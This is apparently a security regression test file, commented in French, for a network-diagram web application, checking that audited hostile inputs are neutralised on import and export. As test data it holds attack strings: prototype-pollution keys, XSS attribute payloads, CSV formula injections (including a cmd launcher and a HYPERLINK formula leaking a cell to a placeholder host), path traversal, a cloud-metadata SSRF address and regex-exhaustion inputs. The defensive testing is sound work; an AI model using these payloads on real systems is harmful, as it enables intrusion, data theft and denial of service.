import assert from 'node:assert/strict'
import { describe, it } from 'node:test'
import { schemaARouvrir } from '../../src/store/useSession.ts'
import { adresseDeLot } from '../../src/lib/tables.ts'
import { analyserDescription } from '../../src/lib/assistant.ts'

/**
 * Essais de sécurité de l'application web.
 *
 * Un schéma se partage : il arrive du serveur, d'un fichier reçu par courriel, du
 * presse-papiers. Tout ce qu'il contient est donc une donnée venue d'ailleurs. Chaque essai
 * rejoue une valeur hostile relevée lors de l'audit et passe quand elle est sans effet.
 */

const { parseDiagram, parseClasseur } = await import('../../src/lib/storage.ts')
const { rackOccupancy } = await import('../../src/lib/racks.ts')
const { inventoryToCsv, inventoryFromCsv } = await import('../../src/lib/inventory.ts')
const { fluxVersCsv, fluxDepuisCsv } = await import('../../src/lib/flows.ts')
const { vlansVersCsv, analyserVlans } = await import('../../src/lib/vlanImport.ts')
const { celluleCsv, lireCelluleCsv } = await import('../../src/lib/csv.ts')
const { versDrawio } = await import('../../src/lib/drawioExport.ts')
const { versionParlee } = await import('../../src/lib/voice.ts')
const { parseQuickImport } = await import('../../src/lib/quickImport.ts')
const { parseLldp } = await import('../../src/lib/discovery.ts')
const { nettoyerPhrase } = await import('../../src/lib/voiceGrammar.ts')
const { analyser } = await import('../../src/lib/pressePapier.ts')
const { fichierDeLogo } = await import('../../src/lib/vendorLogos.ts')
const { ROLES, LINKS } = await import('../../src/lib/catalog.ts')
const { tableauDeBord } = await import('../../src/lib/tableauDeBord.ts')
const { pageInteractive } = await import('../../src/lib/exportHtml.ts')

/** Durée d'un traitement, en millisecondes. */
function duree(travail) {
  const debut = performance.now()
  travail()
  return performance.now() - debut
}

const PIEGES = ['constructor', '__proto__', 'toString', 'hasOwnProperty', 'valueOf']
const noeud = (extra = {}) => ({ id: 'a', kind: 'server', name: 'A', x: 0, y: 0, ...extra })

describe('lecture d’un schéma venu d’ailleurs', () => {
  it('n’accepte pas un nom de propriété héritée comme rôle ou comme type de liaison', () => {
    // « constructor » passait le contrôle `in` : le rendu lisait ensuite une fonction là où
    // il attendait une fiche de rôle, et l'interface entière tombait — pour tous ceux qui
    // ouvraient le schéma partagé, administrateur compris.
    for (const piege of PIEGES) {
      const lu = parseDiagram({
        nodes: [noeud({ role: piege }), noeud({ id: 'b', name: 'B' })],
        links: [{ id: 'l', from: 'a', to: 'b', kind: piege }],
      })
      assert.equal(lu.nodes[0].role, undefined, `rôle « ${piege} »`)
      assert.equal(lu.links[0].kind, 'ethernet', `type « ${piege} »`)
      assert.ok(Object.hasOwn(LINKS, lu.links[0].kind))
    }
    // Les vraies valeurs, elles, restent.
    const vrai = parseDiagram({ nodes: [noeud({ role: 'active' }), noeud({ id: 'b', name: 'B' })], links: [{ from: 'a', to: 'b', kind: 'fiber' }] })
    assert.ok(Object.hasOwn(ROLES, vrai.nodes[0].role))
    assert.equal(vrai.links[0].kind, 'fiber')
  })

  it('laisse le tableau de bord et l’export se calculer sur un schéma piégé', () => {
    const lu = parseDiagram({
      title: 'Piégé',
      nodes: [noeud({ role: 'constructor' }), noeud({ id: 'b', name: 'B', role: '__proto__' })],
      links: [{ id: 'l', from: 'a', to: 'b', kind: 'constructor' }],
    })
    assert.doesNotThrow(() => tableauDeBord([lu], 'Piégé', 0))
    assert.doesNotThrow(() => pageInteractive('Piégé', [{ nom: 'Page', diagram: lu, vues: [] }]))
  })

  it('borne les nombres : hauteur en baie, position, couche, puissance', () => {
    const lu = parseDiagram({
      nodes: [noeud({ rack: 'r1', rackUnit: 1e9, heightU: 1e9, powerW: 1e308, x: 1e308, y: -1e308, rank: 1e9 })],
      racks: [{ id: 'r1', name: 'Baie', units: 42 }],
    })
    const [n] = lu.nodes
    assert.ok(n.heightU >= 1 && n.heightU <= 60, `hauteur ${n.heightU}`)
    assert.ok(n.rackUnit >= 1 && n.rackUnit <= 60, `emplacement ${n.rackUnit}`)
    assert.ok(n.powerW <= 1_000_000)
    assert.ok(Math.abs(n.x) <= 10_000_000 && Math.abs(n.y) <= 10_000_000)
    assert.ok(Number.isInteger(n.rank) && n.rank >= 0 && n.rank <= 8, `couche ${n.rank}`)
  })

  it('calcule l’occupation d’une baie sans dépendre de la hauteur annoncée', () => {
    // Une hauteur d'un milliard d'unités faisait tourner la boucle d'occupation jusqu'à
    // l'épuisement de la mémoire — sur l'accueil de la nouvelle interface, donc à l'ouverture.
    const baie = { id: 'r1', name: 'Baie', units: 42 }
    const page = { title: 'T', nodes: [{ ...noeud(), rack: 'r1', rackUnit: 1, heightU: 1e9 }], links: [], racks: [baie] }
    let occupation
    const temps = duree(() => {
      occupation = rackOccupancy(page, baie)
    })
    assert.ok(temps < 200, `${Math.round(temps)} ms`)
    assert.equal(occupation.outOfBounds.length, 1)
  })

  it('refuse une couleur de VLAN qui n’en est pas une', () => {
    const lu = parseDiagram({ nodes: [], links: [], vlans: [{ id: '10', color: 'red" onmouseover="alert(1)' }, { id: '20', color: '#1d4ed8' }] })
    assert.equal(lu.vlans[0].color, undefined)
    assert.equal(lu.vlans[1].color, '#1d4ed8')
  })

  it('refuse un schéma démesuré au lieu de figer le navigateur', () => {
    const beaucoup = Array.from({ length: 20_001 }, (_, i) => ({ id: `n${i}`, kind: 'server', name: `S${i}` }))
    assert.throws(() => parseDiagram({ nodes: beaucoup, links: [] }), /trop volumineux/)
    const pages = Array.from({ length: 201 }, (_, i) => ({ title: 'T', pageName: `P${i}`, nodes: [], links: [] }))
    assert.throws(() => parseClasseur({ pages }), /trop volumineux/)
    // Un texte interminable est coupé, pas recopié.
    const lu = parseDiagram({ nodes: [noeud({ name: 'N'.repeat(100_000), notes: 'x'.repeat(100_000) })], links: [] })
    assert.ok(lu.nodes[0].name.length <= 4000)
    assert.ok(lu.nodes[0].notes.length <= 4000)
  })

  it('valide ce qui vient du presse-papiers comme ce qui vient d’un fichier', () => {
    const colle = analyser(
      JSON.stringify({
        format: 'netschema/selection',
        nodes: [noeud({ role: 'constructor', heightU: 1e9 }), noeud({ id: 'b', name: 'B' })],
        links: [{ id: 'l', from: 'a', to: 'b', kind: '__proto__' }],
        annotations: [{ id: 'x', kind: 'note', x: 0, y: 0, w: 10, h: 10, color: 'red;fillColor=url(javascript:1)' }],
      }),
    )
    assert.ok(colle)
    assert.equal(colle.nodes[0].role, undefined)
    assert.ok(colle.nodes[0].heightU <= 60)
    assert.equal(colle.links[0].kind, 'ethernet')
    assert.equal(colle.annotations[0].color, undefined)
    assert.equal(analyser('{"format":"autre"}'), null)
  })
})

describe('exports CSV', () => {
  const FORMULES = ['=HYPERLINK("http://exemple.invalid/?"&A1;"clic")', '+1+1', '-2+3', '@SUM(A1)', "=cmd|' /C calc'!A0", '\t=1+1', '\r=1+1']

  it('neutralise une cellule qui commence comme une formule', () => {
    for (const formule of FORMULES) {
      const cellule = celluleCsv(formule)
      assert.doesNotMatch(cellule.replace(/^"/, ''), /^[=+\-@\t\r]/, formule)
      // Aller-retour : la valeur d'origine revient intacte à la relecture.
      assert.equal(lireCelluleCsv(cellule.replace(/^"|"$/g, '').replace(/""/g, '"')), formule)
    }
    // Un nombre signé n'est pas une formule ; un texte ordinaire n'est pas touché.
    assert.equal(celluleCsv('-5'), '-5')
    assert.equal(celluleCsv('+33 1 02 03 04 05'), "\"'+33 1 02 03 04 05\"")
    assert.equal(celluleCsv('SW-CORE-01'), 'SW-CORE-01')
    assert.equal(celluleCsv('a;b'), '"a;b"')
  })

  it('protège l’inventaire, la matrice de flux et le plan d’adressage', () => {
    const page = { title: 'T', nodes: [noeud({ name: '=1+1', notes: '@SUM(A1)', vendor: '+cmd' })], links: [] }
    const debuts = (csv) =>
      csv
        .replace(/^﻿/, '')
        .split(/\r?\n/)
        .slice(1)
        .flatMap((ligne) => ligne.split(';'))
        .map((cellule) => cellule.replace(/^"/, ''))
    for (const cellule of debuts(inventoryToCsv(page, page.nodes))) assert.doesNotMatch(cellule, /^[=+@]/, cellule)
    for (const cellule of debuts(fluxVersCsv([{ id: 'f', from: '=A1', to: '+B1', service: '@x', notes: '=1+1' }]))) assert.doesNotMatch(cellule, /^[=+@]/, cellule)
    for (const cellule of debuts(vlansVersCsv([{ id: '10', name: '=1+1', subnet: '@SUM(A1)', notes: '+cmd' }]))) assert.doesNotMatch(cellule, /^[=+@]/, cellule)
  })

  it('relit ses propres exports sans garder la marque de protection', () => {
    const page = { title: 'T', nodes: [noeud({ name: 'SRV-01', notes: '=à vérifier' })], links: [] }
    const relu = inventoryFromCsv(inventoryToCsv(page, page.nodes))
    assert.equal(relu.rows[0].patch.notes, '=à vérifier')
    const flux = fluxDepuisCsv(fluxVersCsv([{ id: 'f', from: 'A', to: 'B', notes: '-voir ticket' }]))
    assert.equal(flux.flows[0].notes, '-voir ticket')
    const vlans = analyserVlans(vlansVersCsv([{ id: '10', name: 'Serveurs', notes: '=à revoir' }]))
    assert.equal(vlans.vlans[0].notes, '=à revoir')
  })
})

describe('export draw.io', () => {
  it('ne fait pas interpréter un nom comme du HTML par le destinataire', () => {
    // Les valeurs étaient échappées pour XML mais déclarées « html=1 » : une fois le XML
    // décodé, draw.io recevait la balise telle quelle comme libellé HTML.
    const charge = '"><img src=x onerror=alert(1)>'
    const page = {
      title: 'T',
      nodes: [noeud({ name: charge }), noeud({ id: 'b', name: 'B' })],
      links: [{ id: 'l', from: 'a', to: 'b', kind: 'ethernet', label: charge }],
      annotations: [{ id: 'n', kind: 'note', text: charge, x: 0, y: 0, w: 100, h: 50 }],
    }
    const xml = versDrawio([page], 'T')
    // Plus aucun libellé n'est déclaré comme du HTML : un chevron reste un chevron, affiché.
    assert.doesNotMatch(xml, /html=1/)
    // Le texte, lui, est bien là, échappé pour XML — rien n'est perdu.
    const valeurs = [...xml.matchAll(/value="([^"]*)"/g)].map((m) => m[1])
    assert.ok(valeurs.filter((v) => v.includes('&lt;img src=x onerror=alert(1)&gt;')).length >= 3)
    assert.doesNotMatch(xml, /<img/i)
    // Les lignes d'un libellé d'équipement restent des lignes.
    assert.match(xml, /value="B&#10;/)
  })
})

describe('textes hostiles', () => {
  it('ne se fige pas sur une énumération lue à voix haute', () => {
    // Expression exponentielle : 28 éléments (170 caractères) demandaient une minute.
    const message = `Voici : ${Array.from({ length: 24 }, (_, i) => `SW${i}`).join(', ')} : fin`
    assert.ok(duree(() => versionParlee(message)) < 300)
    assert.ok(duree(() => versionParlee(`Voici : ${'a, '.repeat(5000)} : fin`)) < 300)
    // Le comportement voulu demeure : une longue énumération n'est pas récitée.
    assert.equal(versionParlee('Trois baies : A, B, C, D, E.'), 'Trois baies.')
  })

  it('ne se fige pas sur un plan d’adressage piégé', () => {
    const ligne = `1 a${' '.repeat(3000)}x`
    assert.ok(duree(() => analyserVlans(ligne)) < 300)
    assert.ok(duree(() => parseQuickImport(`vlan ${ligne}`)) < 300)
    // Un vrai tableau de commutateur reste reconnu.
    const lu = analyserVlans('10   Serveurs                 active    Gi1/0/1\n20   Postes                   active    Gi1/0/2')
    assert.deepEqual(lu.vlans.map((v) => [v.id, v.name]), [['10', 'Serveurs'], ['20', 'Postes']])
  })

  it('ne se fige pas sur un import rapide, une découverte ou une phrase démesurés', () => {
    assert.ok(duree(() => parseQuickImport('a'.repeat(60_000))) < 300)
    assert.ok(duree(() => parseLldp('\n'.repeat(15_000))) < 300)
    assert.ok(duree(() => parseLldp(' \n'.repeat(15_000))) < 300)
    assert.ok(duree(() => nettoyerPhrase(', '.repeat(40_000))) < 300)
    // Les entrées ordinaires gardent leur sens.
    assert.equal(parseQuickImport('FW-01 -> SW-CORE-01').links.length, 1)
    assert.equal(nettoyerPhrase('ajoute un pare-feu, s’il te plaît'), nettoyerPhrase('ajoute un pare-feu'))
  })

  it('ne prend pas un mot hérité pour un mot connu à l’import rapide', () => {
    for (const piege of PIEGES) {
      const lu = parseQuickImport(`A -> B : ${piege}\nC ; role=${piege}`)
      for (const lien of lu.links) assert.ok(Object.hasOwn(LINKS, lien.kind), `type « ${String(lien.kind)} »`)
      for (const n of lu.nodes) assert.ok(n.role === undefined || Object.hasOwn(ROLES, n.role), `rôle « ${String(n.role)} »`)
    }
  })
})

describe('logos déposés par l’installation', () => {
  it('n’accepte qu’un nom de fichier image, sans chemin', () => {
    for (const bon of ['cisco.svg', 'fortinet.png', 'hpe-aruba.webp', 'Juniper_2.JPG']) assert.equal(fichierDeLogo(bon), bon)
    // Un manifeste hostile faisait embarquer n'importe quelle réponse du serveur — la liste
    // des schémas, par exemple — dans tous les exports, sous forme de « logo ».
    for (const piege of ['../api/diagrams', '..%2Fapi%2Fusers', '/api/session', 'https://exemple.invalid/x.svg', 'a/b.svg', 'logo.svg?x=1', 'index.json', '.svg', '']) {
      assert.equal(fichierDeLogo(piege), null, piege)
    }
  })
})

describe('schéma qui ne s’affiche pas', () => {
  const projets = [{ id: 'a' }, { id: 'b' }]

  it('rouvre le dernier schéma travaillé, sinon le premier', () => {
    assert.equal(schemaARouvrir(projets, 'b', false)?.id, 'b')
    assert.equal(schemaARouvrir(projets, 'disparu', false)?.id, 'a')
    assert.equal(schemaARouvrir(projets, null, false)?.id, 'a')
    assert.equal(schemaARouvrir([], 'a', false), undefined)
  })

  it('ne rouvre rien d’office après « Fermer ce schéma »', () => {
    // Sinon le schéma fautif — le seul, le dernier ou le premier de la liste — revenait
    // aussitôt, et l'écran de secours avec lui.
    assert.equal(schemaARouvrir(projets, 'b', true), undefined)
    assert.equal(schemaARouvrir(projets, null, true), undefined)
  })
})

describe('source de catalogue', () => {
  const page = 'https://netschema.exemple.invalid/app/'

  it('lit les lots là où l’index a été lu', () => {
    assert.equal(adresseDeLot('./catalog', 'cisco.json', page), 'https://netschema.exemple.invalid/app/catalog/cisco.json')
    assert.equal(adresseDeLot('https://depot.exemple.invalid/lots/', 'reseau/hpe.json', page), 'https://depot.exemple.invalid/lots/reseau/hpe.json')
  })

  it('refuse un lot qui désigne une autre machine ou sort du dossier', () => {
    // Un index hostile faisait interroger n'importe quelle adresse par chaque poste, au démarrage.
    for (const piege of ['https://autre.exemple.invalid/x.json', '//autre.exemple.invalid/x.json', 'http://169.254.169.254/latest/meta-data', '../api/diagrams', '/api/users', '..%2f..%2fapi', 'javascript:alert(1)']) {
      const lue = adresseDeLot('./catalog', piege, page)
      assert.ok(lue === null || lue.startsWith('https://netschema.exemple.invalid/app/catalog/'), piege + ' → ' + lue)
    }
    assert.equal(adresseDeLot('./catalog', 'https://autre.exemple.invalid/x.json', page), null)
    assert.equal(adresseDeLot('./catalog', '../api/diagrams', page), null)
    assert.equal(adresseDeLot('./catalog', '/api/users', page), null)
  })
})

describe('description libre', () => {
  it('ne se fige pas sur un texte démesuré', () => {
    const vide = parseDiagram({ nodes: [], links: [] })
    assert.ok(duree(() => analyserDescription('un pare-feu, '.repeat(200_000), vide)) < 1500)
    assert.ok(duree(() => analyserDescription(' '.repeat(500_000), vide)) < 300)
    assert.equal(analyserDescription('un pare-feu et deux switchs', vide).noeuds, 3)
  })
})
